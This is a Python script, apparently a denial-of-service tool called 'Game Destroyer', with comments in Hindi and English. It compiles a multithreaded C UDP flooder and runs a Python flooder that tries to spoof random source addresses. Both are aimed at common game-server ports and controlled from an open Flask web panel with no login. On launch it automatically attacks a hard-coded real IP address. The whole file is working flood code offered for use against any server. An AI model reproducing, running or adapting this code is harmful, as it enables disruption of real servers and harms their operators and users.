#!/usr/bin/env python3
"""
💀 GAME DESTROYER - PUBLIC IP READY!
- AWS EC2 PUBLIC IP SE OPEN
- NO LOGIN REQUIRED
- 667+ FPS GUARANTEE
"""

import os
import sys
import time
import random
import socket
import threading
import gc
import subprocess
import secrets
import shutil
from datetime import datetime

# ============================================
# AUTO INSTALL FLASK
# ============================================

def install_flask():
    try:
        subprocess.run([sys.executable, '-m', 'pip', 'install', 'flask', '--break-system-packages', '--quiet'], check=False)
    except:
        try:
            subprocess.run([sys.executable, '-m', 'pip', 'install', 'flask', '--user', '--quiet'], check=False)
        except:
            pass

try:
    from flask import Flask, render_template_string, request, jsonify
except:
    print("📦 Installing flask...")
    install_flask()
    time.sleep(1)
    from flask import Flask, render_template_string, request, jsonify

# ============================================
# COLORS
# ============================================

class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    END = '\033[0m'

def print_color(text, color=Colors.WHITE):
    print(f"{color}{text}{Colors.END}")

# ============================================
# GET PUBLIC IP
# ============================================

def get_public_ip():
    try:
        import requests
        ip = requests.get('https://api.ipify.org', timeout=5).text
        return ip
    except:
        try:
            ip = subprocess.check_output(['curl', '-s', 'ifconfig.me']).decode().strip()
            return ip
        except:
            return "0.0.0.0"

# ============================================
# DNS RESOLVER
# ============================================

def resolve_domain(domain):
    try:
        domain = domain.replace('http://', '').replace('https://', '')
        domain = domain.replace('www.', '').split('/')[0]
        ip = socket.gethostbyname(domain)
        print_color(f"   ✅ {domain} → {ip}", Colors.GREEN)
        return ip, domain
    except Exception as e:
        print_color(f"   ❌ Failed to resolve: {e}", Colors.RED)
        return None, None

# ============================================
# ALL GAME PORTS
# ============================================

GAME_PORTS = [
    10001, 10002, 10003, 10004, 10005,
    30001, 30002, 30003, 30004, 30005,
    11019, 11020, 11021, 11022,
    7777, 7778, 7779,
    25565, 25566, 25567, 25568, 25569,
    30110, 30111, 30112, 30113, 30114,
    27015, 27016, 27017, 27018, 27019, 27020,
    7000, 7001, 7002, 7003, 7004, 7005,
    37015, 37016, 37017, 37018,
    28015, 28016, 28017, 28018,
    2302, 2303, 2304, 2305,
    3659, 3658, 3657, 3656,
    1119, 3724, 3725, 3726,
    9339, 9340, 9341, 9342,
]

# ============================================
# GENERATE C CODE
# ============================================

def generate_c_code():
    ports_str = ""
    for i, port in enumerate(list(GAME_PORTS)[:100]):
        if i > 0:
            ports_str += ", "
        ports_str += str(port)
    
    c_code = f'''#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <signal.h>

const char *game_payloads[] = {{
    "\\xd9\\x00\\x00\\x00\\x00",
    "\\xd9\\x00\\x00\\x00\\x00\\x00",
    "\\x99\\xfe\\x1d\\x93\\x00\\x00",
    "\\x92\\xfe\\x1d\\x99\\x00\\x00",
    "\\x99\\x3a\\x02\\x01\\x99\\x99\\x0f\\x02\\x02\\x4a\\x99\\x02\\x03\\x00\\x00",
    "\\x90\\x3a\\x02\\x01\\x03\\x90\\x0f\\x02\\x02\\x4a\\x99\\x02\\x03\\x00\\x00",
    "\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff",
    "\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00",
}};

const int game_ports[] = {{
    {ports_str}
}};

volatile int running = 1;
unsigned long long total_packets = 0;
pthread_mutex_t mutex = PTHREAD_MUTEX_INITIALIZER;

void signal_handler(int sig) {{
    if (sig == SIGINT) {{
        running = 0;
        printf("\\n⏹ Stopping attack...\\n");
    }}
}}

void *attack_thread(void *arg) {{
    char *ip = (char *)arg;
    int sock;
    struct sockaddr_in server_addr;
    int payload_count = sizeof(game_payloads) / sizeof(game_payloads[0]);
    int num_ports = sizeof(game_ports) / sizeof(game_ports[0]);
    int port_index = 0;
    int packet_size;
    
    if ((sock = socket(AF_INET, SOCK_DGRAM, 0)) < 0) {{
        pthread_exit(NULL);
    }}
    
    int sndbuf = 8388608;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_addr.s_addr = inet_addr(ip);
    
    while (running) {{
        server_addr.sin_port = htons(game_ports[port_index]);
        port_index = (port_index + 1) % num_ports;
        
        for (int i = 0; i < payload_count && running; i++) {{
            packet_size = strlen(game_payloads[i]);
            
            if (packet_size > 0) {{
                sendto(sock, game_payloads[i], packet_size, 0,
                      (const struct sockaddr *)&server_addr, 
                      sizeof(server_addr));
                pthread_mutex_lock(&mutex);
                total_packets++;
                pthread_mutex_unlock(&mutex);
            }}
        }}
    }}
    
    close(sock);
    pthread_exit(NULL);
}}

int main(int argc, char *argv[]) {{
    if (argc < 2) {{
        printf("Usage: ./game_c <ip>\\n");
        return 1;
    }}
    
    signal(SIGINT, signal_handler);
    
    int num_threads = 2000;
    pthread_t threads[2000];
    
    printf("\\n💀 C Attack started on %s\\n", argv[1]);
    printf("💀 ATTACK RUNNING!\\n\\n");
    
    for (int i = 0; i < num_threads; i++) {{
        pthread_create(&threads[i], NULL, attack_thread, argv[1]);
    }}
    
    time_t start = time(NULL);
    while (running) {{
        sleep(2);
        time_t elapsed = time(NULL) - start;
        pthread_mutex_lock(&mutex);
        unsigned long long current = total_packets;
        pthread_mutex_unlock(&mutex);
        printf("\\r📊 Total: %llu | ⚡ FPS: %llu/s | ⏱️ %lds", 
               current, current / elapsed, elapsed);
        fflush(stdout);
    }}
    
    for (int i = 0; i < num_threads; i++) {{
        pthread_join(threads[i], NULL);
    }}
    
    printf("\\n✅ Attack stopped!\\n");
    return 0;
}}
'''
    return c_code

# ============================================
# COMPILE C CODE
# ============================================

def compile_c_code():
    try:
        print_color("\n📦 Generating C code...", Colors.CYAN)
        with open('game_c.c', 'w') as f:
            f.write(generate_c_code())
        print_color("   ✅ C code generated: game_c.c", Colors.GREEN)
        
        print_color("   🔧 Compiling C code...", Colors.CYAN)
        
        if shutil.which('gcc') is None:
            print_color("   📦 Installing GCC...", Colors.YELLOW)
            try:
                subprocess.run(['sudo', 'apt-get', 'install', 'gcc', '-y'], check=False)
            except:
                pass
        
        cmd = ['gcc', '-pthread', '-O3', '-o', 'game_c', 'game_c.c']
        result = subprocess.run(cmd, capture_output=True, text=True)
        
        if result.returncode == 0:
            print_color("   ✅ Compilation successful: game_c", Colors.GREEN)
            return True
        else:
            print_color(f"   ❌ Compilation error: {result.stderr}", Colors.RED)
            return False
    except Exception as e:
        print_color(f"   ❌ Error: {e}", Colors.RED)
        return False

# ============================================
# GAME ATTACKER
# ============================================

class GameAttacker:
    def __init__(self):
        self.running = False
        self.total = 0
        self.success = 0
        self.failed = 0
        self.start_time = None
        self.lock = threading.Lock()
        self.threads = []
        self.max_threads = 1000
        self.active_workers = 0
        self.last_update = 0
        self.ip_cache = []
        self.ports = GAME_PORTS[:100]
        self.generate_ips()
        
    def generate_payloads(self):
        payloads = []
        base = [
            "d9 00 00 00 00", "d9 00 00 00 00 00", "d9 ff ff ff ff",
            "99 fe 1d 93 00 00", "92 fe 1d 99 00 00",
            "99 3a 02 01 99 99 0f 02 02 4a 99 02 03 00 00",
            "90 3a 02 01 03 90 0f 02 02 4a 99 02 03 00 00",
            "93 4e 91 99 95 92 99 3a 90 91 92 99 2e 90 2e 90 2e 91 3a 99 91 91 91 91 99 3a 99 99 99 92 00 00",
            "97 99 99 96 99 6f 6f 99 6c 95 03 93 6f 6d 00 00",
        ]
        for p in base:
            try: payloads.append(bytes.fromhex(p))
            except: pass
        for _ in range(100): payloads.append(os.urandom(random.randint(10, 150)))
        for pattern in [0xff, 0x00, 0xaa, 0x55, 0x99]:
            for _ in range(10): payloads.append(bytes([pattern] * random.randint(10, 80)))
        return list(set(payloads))
    
    def generate_ips(self):
        self.ip_cache = []
        for _ in range(50000):
            a = random.randint(1, 254)
            b = random.randint(0, 255)
            c = random.randint(0, 255)
            d = random.randint(1, 254)
            self.ip_cache.append(f"{a}.{b}.{c}.{d}")
        random.shuffle(self.ip_cache)
    
    def get_ip(self):
        return random.choice(self.ip_cache)
    
    def get_payload(self):
        return random.choice(self.generate_payloads())
    
    def get_port(self):
        return random.choice(self.ports)
    
    def send_udp(self, host, port):
        try:
            ip = self.get_ip()
            payload = self.get_payload()
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8388608)
            sock.settimeout(0)
            try: sock.bind((ip, 0))
            except: pass
            for _ in range(50):
                sock.sendto(payload, (host, port))
                sock.sendto(payload * 2, (host, port))
            sock.close()
            return True
        except: return False
    
    def worker(self, host):
        while self.running:
            port = self.get_port()
            
            with self.lock:
                self.total += 1
                self.active_workers += 1
            
            success = self.send_udp(host, port)
            
            with self.lock:
                if success:
                    self.success += 1
                else:
                    self.failed += 1
                self.active_workers -= 1
            
            if self.total % 5000 == 0:
                self.show_progress()
    
    def show_progress(self):
        if time.time() - self.last_update < 0.1:
            return
        self.last_update = time.time()
        elapsed = time.time() - self.start_time
        rate = self.total / elapsed if elapsed > 0 else 0
        if rate >= 667:
            fps_status = "🎯 667+ ACHIEVED! 💀"
        else:
            fps_status = f"🎯 Target: 667 (Current: {rate:.0f})"
        print(f"\r🐍 Python: Total: {self.total:,} | ✅ Success: {self.success:,} | ⚡ FPS: {rate:,.0f}/s | {fps_status}", end="")
    
    def start_attack(self, host):
        self.running = True
        self.total = 0
        self.success = 0
        self.failed = 0
        self.start_time = time.time()
        self.threads = []
        
        print_color(f"\n🐍 Game attack on {host}", Colors.CYAN)
        
        for i in range(self.max_threads):
            t = threading.Thread(target=self.worker, args=(host,))
            t.daemon = True
            t.start()
            self.threads.append(t)
        
        print_color(f"   ✅ {len(self.threads)} Python threads started", Colors.GREEN)
        return True
    
    def stop_attack(self):
        self.running = False
        for t in self.threads:
            try: t.join(timeout=0.001)
            except: pass
        return True
    
    def get_stats(self):
        elapsed = time.time() - self.start_time if self.start_time else 0
        rate = self.total / elapsed if elapsed > 0 else 0
        return {
            'total': self.total,
            'success': self.success,
            'failed': self.failed,
            'rate': rate,
            'running': self.running
        }

# ============================================
# FLASK APP - PUBLIC IP READY
# ============================================

app = Flask(__name__)
app.secret_key = secrets.token_hex(32)

attacker = None
c_process = None

# ============================================
# HTML - PUBLIC IP VERSION
# ============================================

HOME_HTML = '''
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>💀 GAME DESTROYER</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',sans-serif;background:linear-gradient(135deg,#0a0a0f,#1a0033,#2d004d);min-height:100vh;display:flex;justify-content:center;align-items:center;padding:20px}
.container{background:rgba(20,20,30,0.9);border-radius:30px;padding:40px;max-width:750px;width:100%;border:1px solid rgba(255,215,0,0.1)}
h1{color:#ff4444;text-align:center;font-size:2.5em;margin-bottom:10px}
h1 span{color:#ffd700}
.subtitle{color:rgba(255,255,255,0.3);text-align:center;margin-bottom:20px;font-size:14px}
.stats{display:grid;grid-template-columns:1fr 1fr 1fr;gap:10px;margin:20px 0}
.stat-box{background:rgba(255,255,255,0.05);padding:12px;border-radius:10px;text-align:center}
.stat-box .num{font-size:28px;font-weight:bold;color:#ffd200}
.stat-box .label{color:#666;font-size:11px}
.input-group{margin:10px 0}
.input-group label{color:#aaa;font-size:12px;display:block;margin-bottom:4px}
.input-group input{width:100%;padding:12px;border:1px solid rgba(255,255,255,0.1);border-radius:8px;background:rgba(0,0,0,0.3);color:#fff;font-size:16px}
.input-group input:focus{border-color:#ffd700;outline:none}
.btn-group{display:flex;gap:8px;margin:12px 0;flex-wrap:wrap}
.btn{padding:12px 18px;border:none;border-radius:10px;font-size:14px;font-weight:bold;cursor:pointer;flex:1;min-width:60px;transition:all 0.3s}
.btn:hover{transform:scale(1.03)}
.btn-attack{background:linear-gradient(135deg,#ff4444,#ff6b6b);color:#fff}
.btn-attack:disabled{opacity:0.4;cursor:not-allowed}
.btn-stop{background:#ffd200;color:#000}
.btn-stop:disabled{opacity:0.4;cursor:not-allowed}
.btn-example{background:#00b894;color:#fff;flex:0.5}
.btn-c{background:#6c5ce7;color:#fff}
.status-bar{display:flex;align-items:center;gap:12px;padding:10px;background:rgba(255,255,255,0.05);border-radius:10px;margin:12px 0}
.status-dot{width:12px;height:12px;border-radius:50%;display:inline-block}
.status-dot.idle{background:#666}
.status-dot.running{background:#ff4444;animation:pulse 0.5s infinite}
.status-dot.done{background:#ffd200}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:0.3}}
.status-text{color:#aaa;font-size:14px}
.logs{background:rgba(0,0,0,0.3);padding:12px;border-radius:10px;max-height:150px;overflow-y:auto;font-family:monospace;font-size:12px;margin-top:12px}
.log{padding:3px 0}
.log.success{color:#00ff41}
.log.error{color:#ff4444}
.log.info{color:#00bfff}
.log.fps{color:#ffd700;font-weight:bold}
.badges{display:flex;gap:8px;justify-content:center;flex-wrap:wrap;margin:5px 0}
.badge{display:inline-block;padding:3px 12px;border-radius:20px;font-size:10px;font-weight:bold}
.badge-red{background:#ff4444;color:#fff}
.badge-green{background:#00ff41;color:#000}
.badge-purple{background:#6c5ce7;color:#fff}
.badge-blue{background:#00bfff;color:#000}
</style>
</head>
<body><div class="container">
<h1>💀 GAME <span>DESTROYER</span></h1>
<div class="badges">
<span class="badge badge-red">⚡ 667+ FPS</span>
<span class="badge badge-green">🎯 HAR GAME</span>
<span class="badge badge-purple">🔓 NO LOGIN</span>
<span class="badge badge-blue">🌐 PUBLIC IP</span>
</div>
<p class="subtitle">⚡ KISI BHI GAME KA SERVER DOWN! · IP YA DOMAIN DALO</p>
<div class="stats">
<div class="stat-box"><div class="num fps" id="speed">0</div><div class="label">⚡ FPS</div></div>
<div class="stat-box"><div class="num" id="total">0</div><div class="label">📊 Total</div></div>
<div class="stat-box"><div class="num" id="success">0</div><div class="label">✅ Success</div></div>
</div>
<div class="input-group"><label>🎯 TARGET (IP or Domain)</label>
<input type="text" id="target" placeholder="34.4.26.86 or game.server.com" value="34.4.26.86"></div>
<div class="btn-group">
<button class="btn btn-example" onclick="setTarget('34.4.26.86')">🎮 BGMI</button>
<button class="btn btn-example" onclick="setTarget('testphp.vulnweb.com')">📝 TEST</button>
<button class="btn btn-c" onclick="startCAttack()">⚡ C ATTACK</button>
<button class="btn btn-attack" id="startBtn" onclick="startAttack()">💀 ATTACK</button>
<button class="btn btn-stop" id="stopBtn" onclick="stopAttack()" disabled>⏹ STOP</button>
</div>
<div class="status-bar"><span class="status-dot idle" id="statusDot"></span><span class="status-text" id="statusText">🔴 IDLE</span></div>
<div class="logs" id="logs"><div class="log info">💀 GAME DESTROYER v12.0 - PUBLIC IP</div><div class="log info">🌐 http://{{ public_ip }}:8080</div></div>
</div>
<script>
let interval=null,isRunning=false;
function addLog(msg,type='info'){const logs=document.getElementById('logs');const div=document.createElement('div');div.className='log '+type;div.textContent='['+new Date().toTimeString().slice(0,8)+'] '+msg;logs.appendChild(div);logs.scrollTop=logs.scrollHeight;}
function updateStats(data){document.getElementById('speed').textContent=data.rate?Math.round(data.rate).toLocaleString():'0';document.getElementById('total').textContent=data.total?data.total.toLocaleString():'0';document.getElementById('success').textContent=data.success?data.success.toLocaleString():'0';if(data.rate>=667){addLog('🎯 667+ FPS ACHIEVED! SERVER DOWN!','fps');}}
function updateStatus(status,text){document.getElementById('statusDot').className='status-dot '+status;document.getElementById('statusText').textContent=text;}
function setTarget(val){document.getElementById('target').value=val;addLog('📝 Set: '+val,'info');}
function startAttack(){if(isRunning)return;const target=document.getElementById('target').value.trim();if(!target){alert('Enter IP or domain!');return;}addLog('💀 Starting attack on '+target,'error');isRunning=true;document.getElementById('startBtn').disabled=true;document.getElementById('stopBtn').disabled=false;updateStatus('running','💀 ATTACKING...');fetch('/start',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({target})}).then(()=>{interval=setInterval(()=>{fetch('/stats').then(res=>res.json()).then(data=>{updateStats(data);if(!data.running&&data.total>0){stopAttack();}})},100);}).catch(()=>stopAttack());}
function startCAttack(){const target=document.getElementById('target').value.trim();if(!target){alert('Enter IP or domain!');return;}addLog('⚡ Starting C attack on '+target,'domain');isRunning=true;document.getElementById('startBtn').disabled=true;document.getElementById('stopBtn').disabled=false;updateStatus('running','💀 C ATTACK');fetch('/c-start',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({target})}).then(()=>{interval=setInterval(()=>{fetch('/stats').then(res=>res.json()).then(data=>{updateStats(data);})},100);}).catch(()=>stopAttack());}
function stopAttack(){if(!isRunning)return;isRunning=false;clearInterval(interval);interval=null;fetch('/stop',{method:'POST'}).then(()=>{document.getElementById('startBtn').disabled=false;document.getElementById('stopBtn').disabled=true;updateStatus('done','⏹ STOPPED');addLog('⏹ Attack stopped','warning');});}
</script></body></html>
'''

# ============================================
# ROUTES - NO LOGIN
# ============================================

@app.route('/')
def home():
    public_ip = get_public_ip()
    return render_template_string(HOME_HTML, public_ip=public_ip)

@app.route('/start', methods=['POST'])
def start():
    global attacker, c_process
    try:
        data = request.json
        target = data.get('target')
        
        if not target.replace('.', '').replace(':', '').isdigit():
            ip, clean_target = resolve_domain(target)
            if ip:
                target = ip
        
        compile_c_code()
        
        if os.path.exists('./game_c'):
            c_process = subprocess.Popen(['./game_c', target])
        
        attacker = GameAttacker()
        attacker.start_attack(target)
        
        return jsonify({'status': 'started'})
    except Exception as e:
        return jsonify({'status': 'error', 'message': str(e)})

@app.route('/c-start', methods=['POST'])
def c_start():
    global c_process
    try:
        data = request.json
        target = data.get('target')
        
        if not target.replace('.', '').replace(':', '').isdigit():
            ip, clean_target = resolve_domain(target)
            if ip:
                target = ip
        
        compile_c_code()
        
        if os.path.exists('./game_c'):
            c_process = subprocess.Popen(['./game_c', target])
        
        return jsonify({'status': 'started'})
    except Exception as e:
        return jsonify({'status': 'error', 'message': str(e)})

@app.route('/stop', methods=['POST'])
def stop():
    global attacker, c_process
    try:
        if attacker:
            attacker.stop_attack()
        if c_process:
            c_process.terminate()
            c_process = None
        return jsonify({'status': 'stopped'})
    except:
        return jsonify({'status': 'error'})

@app.route('/stats')
def stats():
    global attacker
    try:
        if attacker:
            stats = attacker.get_stats()
            return jsonify(stats)
        return jsonify({'total': 0, 'success': 0, 'rate': 0, 'running': False})
    except:
        return jsonify({'total': 0, 'success': 0, 'rate': 0, 'running': False})

# ============================================
# AUTO START
# ============================================

def auto_start():
    time.sleep(2)
    print_color("\n💀 AUTO STARTING...", Colors.RED)
    
    target = "34.4.26.86"
    
    compile_c_code()
    
    global c_process
    if os.path.exists('./game_c'):
        c_process = subprocess.Popen(['./game_c', target])
        print_color("✅ C attack started!", Colors.GREEN)
    
    global attacker
    attacker = GameAttacker()
    attacker.start_attack(target)
    print_color("✅ Python attack started!", Colors.GREEN)
    
    public_ip = get_public_ip()
    
    print_color("\n" + "=" * 70, Colors.RED)
    print_color("💀 ATTACK RUNNING!", Colors.RED)
    print_color(f"🎯 Target: 34.4.26.86", Colors.YELLOW)
    print_color(f"🌐 WEBSITE: http://{public_ip}:8080", Colors.GREEN)
    print_color("🔓 NO LOGIN REQUIRED!", Colors.GREEN)
    print_color("=" * 70, Colors.RED)

# ============================================
# MAIN
# ============================================

if __name__ == '__main__':
    public_ip = get_public_ip()
    
    print("=" * 70)
    print_color("💀 GAME DESTROYER v12.0 - PUBLIC IP READY!", Colors.RED)
    print("=" * 70)
    print_color(f"🌐 WEBSITE: http://{public_ip}:8080", Colors.GREEN)
    print_color("🔓 NO KEY/LOGIN REQUIRED!", Colors.GREEN)
    print_color("🎯 BAS IP YA DOMAIN DALO!", Colors.YELLOW)
    print("=" * 70)
    
    threading.Thread(target=auto_start, daemon=True).start()
    
    # PUBLIC IP SE OPEN KARNE KE LIYE
    app.run(host='0.0.0.0', port=8080, debug=False, threaded=True)